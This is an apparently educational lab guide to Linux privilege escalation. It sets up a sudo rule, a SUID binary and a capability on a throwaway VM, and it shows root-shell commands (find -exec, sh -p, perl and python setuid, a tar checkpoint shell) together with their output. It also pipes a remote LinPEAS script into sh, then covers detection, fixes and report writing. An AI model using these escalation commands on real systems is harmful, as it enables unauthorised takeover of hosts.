---
title: 'Linux privilege escalation: enumerate by hand, then escalate for real'
seoTitle: 'Linux privilege escalation by hand'
date: '2026-12-25'
stage: '04'
order: 1
level: 'Intermediate'
cheatsheet: 'linux-windows-privilege-escalation'
summary: 'You have a shell as a low-privilege user. Find the one misconfiguration that makes you root — a sudo rule, a SUID binary, a Linux capability — by enumerating the box by hand, not by firing a script and hoping. Every command here was run against a real box, with the output it produced and the trace it left for a defender.'
---

You have landed a shell. It belongs to `www-data`, or a service account, or some developer who reused a password — a user who can do almost nothing. Privilege escalation is the step that turns that foothold into `root`, and on Linux it is almost never a magic exploit. It is one small mistake the administrator made: a sudo rule that is too generous, a program that runs as root when it should not, a permission set one digit too wide.

The skill is not memorising exploits. It is enumeration: asking the box a fixed set of questions, in order, and recognising the answer that is out of place. A script like LinPEAS asks those same questions in two seconds, but if you cannot read its output you cannot act on it, and you will miss the finding that needs a human to notice. So you learn the questions first.

This guide is the long version of the [privilege escalation cheatsheet](/cheatsheets/linux-windows-privilege-escalation.pdf). It covers Linux local privilege escalation by manual enumeration, with three escalation paths worked end to end. Windows, kernel exploits and pivoting are out of scope here; the last section says where they live.

:::warning Scope first
Everything below gives you a real root shell on the box you run it on. Do it only on a throwaway virtual machine you own, or a lab you have written permission to attack. Creating these weaknesses on a machine that matters, or running the exploits against one you are not authorised to test, is the kind of thing that ends engagements and careers.
:::

## Set up a box you can break

You need one throwaway Linux VM — a default Ubuntu or Debian install is fine. Everything here was captured on Ubuntu 24.04. As root on that VM, create a low-privilege user and three separate weaknesses, one for each path this guide teaches. Read each line before you run it; none of it is long.

```bash
sudo useradd -m -s /bin/bash leo && echo 'leo:leo123' | sudo chpasswd
```

A sudo rule that lets `leo` run one specific program as root without a password:

```bash
echo 'leo ALL=(ALL) NOPASSWD: /usr/bin/find' | sudo tee /etc/sudoers.d/leo
sudo chmod 440 /etc/sudoers.d/leo
```

A SUID copy of `find`, the kind of "handy admin tool left in `/opt`" you meet often:

```bash
sudo mkdir -p /opt/tools
sudo cp /usr/bin/find /opt/tools/pfind && sudo chmod 4755 /opt/tools/pfind
```

A Linux capability on a copy of `perl`, the modern cousin of SUID that most people forget to check:

```bash
sudo cp "$(which perl)" /opt/tools/pcap && sudo setcap cap_setuid+ep /opt/tools/pcap
```

Now become the low-privilege user. From here on you are `leo`, and everything you do is what an attacker does with a fresh foothold. The password is `leo123`.

```bash
su - leo
```

## Step 1: Land and get your bearings

Before enumerating weaknesses, know where you are standing. The first question is always the same.

```bash
id
```

```text
uid=30033(leo) gid=30033(leo) groups=30033(leo)
```

`leo` is in no interesting groups — not `sudo`, not `docker`, not `adm`. If you saw `docker` or `lxd` here, that alone is often root, because those groups can mount the host filesystem; note it and move on. Next, learn the shape of the box: the kernel, the distribution, and who else has a login shell.

```bash
uname -a; cat /etc/os-release
```

```bash
grep -vE '/(nologin|false)$' /etc/passwd
```

That last command lists only accounts with a real shell, which is your map of who you might become. `/etc/passwd` is world-readable by design, so this never needs a privilege.

One practical note before you dig in: a shell you caught from a reverse connection is often a "dumb" shell with no job control, no arrow keys, and a tendency to die. Stabilise it before you do real work — the [shells and pivoting cheatsheet](/cheatsheets/shells-file-transfer-pivoting.pdf) covers the `python3 pty` upgrade and the `stty` dance. A broken shell will waste more of your time than any enumeration step.

:::question
You land a shell and `id` shows you are in the `docker` group. Why is that often game over before you even check sudo, SUID or capabilities?
--hint
Think about what the `docker` group lets you start, and what you could mount inside the container.
--answer
The `docker` group can start a container that mounts the host's `/` and runs as root inside it, so it is effectively root on the host. The `lxd` group is the same. When a group like that shows up in `id`, note it and stop — you are already done.
:::

## Step 2: Enumerate by hand

Manual privilege escalation is four questions, asked in order. Each one looks for a different class of mistake. You are not hunting randomly; you are working a checklist, and the win is usually in the first two answers.

### Question 1: what can I run as root with sudo?

```bash
sudo -l
```

This asks sudo to list what `leo` is allowed to run. On a well-run box it asks for a password or says nothing. On this one:

```text
User leo may run the following commands on vm:
    (ALL) NOPASSWD: /usr/bin/find
```

Read that carefully. `leo` can run `/usr/bin/find` **as any user, with no password**. That looks harmless — it is just a search tool. It is not, and Step 3 shows why. Any single line in `sudo -l` that names a program is worth checking, because a surprising number of ordinary programs can be talked into running a shell.

### Question 2: what runs as root that I can touch?

A **SUID** program runs with the privileges of its *owner*, not the user who starts it, whenever the `s` bit is set. A SUID-root binary is a small door into root, and some binaries hold that door open. Find every one on the box.

```bash
find / -perm -4000 -type f 2>/dev/null
```

`-perm -4000` matches the SUID bit, `-type f` limits it to files, and `2>/dev/null` throws away the permission-denied noise so the real list is readable.

```text
/usr/bin/sudo
/usr/bin/mount
/usr/bin/su
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/gpasswd
/opt/tools/pfind
```

Most of that list is normal — `sudo`, `su`, `passwd` and friends are SUID on every Linux box and are not your way in. The one that does not belong is `/opt/tools/pfind`. A SUID binary living under `/opt`, named like an in-house tool, is exactly the kind of thing an admin adds "to make a script work" and forgets. That is your candidate.

### Question 3: what has a capability?

Capabilities are the part almost everyone skips, because they do not show up in the SUID scan above. A **capability** is one slice of root's power handed to a single program — the ability to bind low ports, or change UID, without making the whole binary SUID. They need their own command.

```bash
getcap -r / 2>/dev/null
```

```text
/opt/tools/pcap cap_setuid=ep
```

`cap_setuid` is the right to call `setuid()` — to *become any user, including root*. A program that can do that is as good as SUID-root to you, and a pure SUID hunt would have walked straight past it.

### Question 4: what is writable that should not be?

The fourth question is the broad sweep: files and directories you can write that are owned or used by root — a world-writable script a root cron job runs, a writable `/etc/passwd`, a service file you can edit. On this box there is nothing to find, which is the normal result; it is a question you still have to ask, because when it does hit, it is usually a clean root. The cheatsheet lists the exact `find -writable` and cron-inspection commands for this sweep.

:::question
A SUID-root binary and a `cap_setuid` capability can each hand you root. Which command finds each one, and why will a single command never find both?
--hint
They are two different kernel mechanisms, so they need two different tools.
--answer
`find / -perm -4000 -type f 2>/dev/null` finds SUID files; `getcap -r / 2>/dev/null` finds capabilities. A capability is not a file-permission bit, so it never appears in a SUID scan. Run both, every time.
:::

## Step 3: Abuse the sudo rule

Back to that `sudo -l` answer: `leo` can run `find` as root. The trick is that `find` has an `-exec` flag that runs any command for each file it finds — and if `find` is running as root, so is whatever `-exec` starts. This is the whole idea behind **GTFOBins**, a catalogue of ordinary programs and the one flag each needs to break out into a shell. When you see a binary in `sudo -l`, GTFOBins is the first place you look.

Point `find` at a single directory and have it exec a shell.

```bash
sudo /usr/bin/find . -maxdepth 0 -exec /bin/sh \; -quit
```

`-maxdepth 0` keeps it to the current directory so it runs exactly once, and `-quit` stops after the first match. The shell it spawns inherits root. Confirm it:

```bash
id
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

That is a full `uid=0` root shell — not a borrowed privilege, the real thing. The lesson generalises: a sudo rule is only as safe as the program it names. `find`, `vim`, `less`, `awk`, `tar`, `python` and dozens more can all spawn a shell, so `NOPASSWD` on any of them is `NOPASSWD` on root.

:::question
Your `sudo -l` says you may run `/usr/bin/tar` as root with no password. Turn that one line into a root shell.
--hint
`tar` has an option that runs a command of your choice mid-archive. Look it up on GTFOBins under "checkpoint".
--answer
`sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`. The `--checkpoint-action` runs your command as root. The lesson generalises to `find`, `vim`, `awk` and the rest: every program in `sudo -l` is worth one look on GTFOBins.
:::

## Step 4: Abuse the SUID binary

The SUID `/opt/tools/pfind` is the same `find` trick, reached a different way. It is already running as its owner, root, every time anyone starts it — no sudo needed. But there is a catch worth understanding, because it trips up every beginner.

Run the obvious version first:

```bash
/opt/tools/pfind . -maxdepth 0 -exec /bin/sh -c id \;
```

```text
uid=30033(leo) gid=30033(leo) groups=30033(leo)
```

Still `leo`. What happened? A SUID binary runs with an elevated **effective** UID but your original **real** UID, and `bash` and `sh`, on startup, drop the effective UID back down to the real one unless you tell them not to. The `-p` flag tells them not to.

```bash
/opt/tools/pfind . -maxdepth 0 -exec /bin/sh -p -c id \;
```

```text
uid=30033(leo) gid=30033(leo) euid=0(root) groups=30033(leo)
```

Now `euid=0(root)`. The real UID is still `leo`, but the *effective* UID is root, and effective is what the kernel checks for permission. From that shell you can read `/etc/shadow`, write anywhere, or call `setuid(0)` to make it a clean `uid=0`. The takeaway: when a SUID exploit "doesn't work," the `-p` flag is the first thing to try, and `euid` is the field to read, not `uid`.

:::question
You run the SUID-root binary below and it spawns a shell. Predict what `id` prints — and name the one flag that changes the answer.
--cmd
/opt/tools/pfind . -maxdepth 0 -exec /bin/sh -c id \;
--hint
A shell resets its effective UID back to your real UID on startup, unless you tell it not to.
--answer
It prints `uid=30033(leo) gid=30033(leo) groups=30033(leo)` — still you. Add `-p` (`/bin/sh -p -c id`) and `euid=0(root)` appears. With a SUID binary, read `euid`, not `uid`, and reach for `-p` first when a shell seems to "drop" root.
:::

## Step 5: Abuse the capability

The capability on `/opt/tools/pcap` is `cap_setuid` — perl is allowed to change its UID to anything. So tell it to become root, then run a command.

```bash
/opt/tools/pcap -e 'use POSIX qw(setuid); setuid(0); system("id");'
```

```text
uid=0(root) gid=30033(leo) groups=30033(leo)
```

`uid=0(root)`. Note the group is still `leo`: `cap_setuid` changes the user, not the group, which is a reminder that capabilities are narrow by design — this one grants exactly the UID change and nothing else, which happens to be all you need. The same capability on `python3` is the more common sighting in the wild (`python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'`), but the principle is identical: a capability is a labelled piece of root, and `cap_setuid`, `cap_setgid` and `cap_dac_override` each hand you a clean path up.

:::question
The capability path gave you `uid=0(root)` but your group stayed `leo`. If a task also needed you to become group 0, what would the box have to grant, and why is `cap_setuid` not enough on its own?
--hint
There is a sibling capability for the group side of the same idea.
--answer
It would need `cap_setgid` (and the program would call `setgid(0)`). `cap_setuid` is exactly one power — change the UID — and nothing else, which is the whole point of capabilities: they are narrow. Here the root UID was all you needed, so it did not matter.
:::

:::detection What a defender sees
This is the half of the job your SOC shift pays for: knowing which of the three paths above a defender could actually catch, and which sail past default logging.

On this box sudo was set to write its own log (`Defaults logfile=/var/log/sudo.log`; on a normal Debian or Ubuntu box the same lines go to `/var/log/auth.log`, and to `/var/log/secure` on RHEL). The sudo abuse from Step 3 is recorded in full:

```text
Dec 25 19:48:58 : leo : PWD=/home/leo ; USER=root ; COMMAND=/usr/bin/find . -maxdepth 0 -exec id ;
```

That line is a gift. It names the user, the target user, and the exact command — and `find ... -exec` run through sudo is a textbook escalation shape. A rule that flags `sudo` invocations of `find`, `vim`, `awk`, `tar` and the other GTFOBins programs would fire on it immediately.

Now the uncomfortable part. Re-read the whole sudo log after running Steps 4 and 5, and the SUID and capability escalations **are not in it**. They never touched sudo, so sudo never logged them. Default Linux logging does not record every program execution, which means the two cleanest paths to root here leave no trace in the one log most teams actually watch.

Catching those needs execve-level auditing — the Linux audit daemon (`auditd`) with a rule on the `execve` syscall, or Sysmon for Linux. This lab box runs neither, so there is no line to show you here, and that gap is the point: if you only watch auth logs, SUID and capability abuse are invisible. In [stage 05](/roadmap/#stage-05) you write the rule that closes the gap. Mapped to MITRE ATT&CK, all three paths are **T1548 — Abuse Elevation Control Mechanism**.
:::

:::question
You ran all three escalations, but only one appears in the sudo log. Which one, and why do the other two leave it empty?
--hint
Only one of the three paths actually calls `sudo`.
--answer
Only the sudo-rule path (Step 3) — sudo logs every command it runs. The SUID and capability escalations never touch sudo, and Linux does not record every program execution by default, so they leave no trace in the auth log and need execve auditing (`auditd` or Sysmon for Linux) instead. All three map to ATT&CK **T1548**.
:::

## Step 6: Fix every path

Breaking it is half the loop; proving the fix is the other half. Each weakness has a precise fix, and each is an instance of least privilege — give an account exactly what it needs and nothing wider.

- **The sudo rule.** `NOPASSWD` on a shell-capable program is the bug. If `leo` genuinely needs to run one task as root, wrap that task in a script that takes no arguments and allow *that*, never a general-purpose tool like `find`. Remove the rule and re-run `sudo -l` to confirm it is gone.
- **The SUID binary.** It almost certainly never needed the SUID bit. Strip it with `sudo chmod -s /opt/tools/pfind`, then re-run your SUID scan and confirm `/opt/tools/pfind` has dropped off the list.
- **The capability.** Remove it with `sudo setcap -r /opt/tools/pcap`, then re-run `getcap -r / 2>/dev/null` and confirm it is gone.

Retesting means proving the original hole is closed, not just that your exact command stopped working. After each fix, run the full enumeration from Step 2 again as `leo` and confirm the box gives you nothing.

:::question
You run `chmod -s` on the SUID binary to fix it. How do you prove it is fixed, instead of assuming it?
--hint
Retesting means proving the hole is closed, not just that one command stopped working.
--answer
Re-run the enumeration — `find / -perm -4000 -type f` — and confirm the binary has dropped off the SUID list, then run the exploit again and confirm you stay your own user. Proving the whole class of bug is gone is the retest; a payload that merely stopped firing is not.
:::

## Step 7: Only now, reach for the scripts

Now that you can do this by hand, an automated enumerator makes sense. [LinPEAS](https://github.com/peass-ng/PEASS-ng) and LinEnum run every check above and a few hundred more, and colour the output so likely wins jump out. Run one after you have your bearings.

```bash
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

But treat it the way you would treat `sqlmap` on a web test: a fast second pass, not a replacement for judgement. The script will flag the sudo rule, the SUID binary and the capability in red — and you will know exactly what each one means and how to turn it into root, because you did it by hand first. A tool that finds a thing you cannot exploit has found you nothing. Read what you have never read before you run code off the internet as a shell pipe into `sh`, too; that command trusts the server completely.

## Step 8: Write the finding

A root shell nobody can reproduce is a story, not a finding. Here is the SUID path written the way a client needs it.

**Title:** Local privilege escalation to root via SUID `find` binary

**Severity:** High. Any local user escalates to root; full compromise of the host.

**Affected:** `/opt/tools/pfind` on the target, a SUID-root copy of `find`.

**Steps:** as the low-privilege user `leo`, run `/opt/tools/pfind . -maxdepth 0 -exec /bin/sh -p \;` and observe a shell with `euid=0(root)`.

**Impact:** read or modify any file, including `/etc/shadow`; full administrative control of the host and anything its credentials reach.

**Fix:** remove the SUID bit (`chmod -s /opt/tools/pfind`); the tool does not require it. Audit all SUID binaries against a known-good baseline.

**Detection:** execution of a non-standard SUID binary, or any `-exec`/`-p` shell spawn from one. Requires `execve` auditing (`auditd` or Sysmon for Linux); auth logs alone will not show it.

That last line is why a SOC background is an edge, not a detour. A finding that tells the client how to *catch* the technique is worth more than one that only says what is broken.

## What this guide does not cover

You did sudo, SUID and capabilities — the three most common local-privesc paths and the ones you will meet first. A real post-exploitation phase has more, so keep the [cheatsheet](/cheatsheets/linux-windows-privilege-escalation.pdf) open and work through what is missing.

- **Cron jobs and PATH hijacking:** writable scripts or writable `PATH` directories that a root job runs.
- **Writable service files and timers:** editing what `systemd` starts as root.
- **Kernel exploits:** a last resort, because a wrong one panics the box — know the kernel version before you reach for one.
- **NFS `no_root_squash`, the `docker`/`lxd` groups, and PATH abuse:** group- and mount-based paths to root.
- **Windows privilege escalation:** token abuse, unquoted service paths and the potato family — on the second half of the cheatsheet.
- **Pivoting:** turning one rooted box into a route to the rest of the network, in the [shells and pivoting cheatsheet](/cheatsheets/shells-file-transfer-pivoting.pdf).

## What to do next

1. Do the three fixes in Step 6, then re-run the Step 2 enumeration and confirm each path is dead.
2. Rebuild the box with a different weakness — a writable root cron, or `cap_setuid` on `python3` — and find it with the same four questions.
3. Look up unfamiliar terms in the [glossary](/glossary/).
4. Next on the [roadmap](/roadmap/) is detection engineering: take the escalations you just ran and write the rule that catches them.
